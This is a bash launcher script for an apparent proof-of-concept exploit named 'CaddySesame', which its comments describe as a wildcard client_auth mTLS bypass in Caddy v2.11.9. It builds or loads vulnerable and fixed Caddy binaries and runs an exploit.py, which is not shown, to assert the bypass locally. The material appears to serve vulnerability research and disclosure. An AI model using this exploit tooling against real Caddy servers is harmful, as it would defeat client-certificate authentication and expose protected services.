#!/usr/bin/env bash
# CaddySesame — wildcard client_auth mTLS bypass in Caddy v2.11.9 (real exploit PoC).
#
# Single entrypoint. Uses the real vulnerable + fixed Caddy binaries cached by
# build.sh, then runs exploit.py, which starts both REAL caddy servers, drives
# them over TLS, and asserts the mTLS bypass.
set -u
cd "$(dirname "$0")"

CACHE="${AIVR_CADDYSESAME_CACHE:-/home/millie/tmp/caddymtls}"
VULN="$CACHE/caddy-vuln.bin"
FIXED="$CACHE/caddy-fixed.bin"

if [ ! -x "$VULN" ] || [ ! -x "$FIXED" ]; then
  echo "[run] binaries not cached — building (needs network on first run)"
  bash build.sh || { echo "RESULT: build failed"; exit 3; }
fi

exec python3 exploit.py --vuln "$VULN" --fixed "$FIXED" "$@"
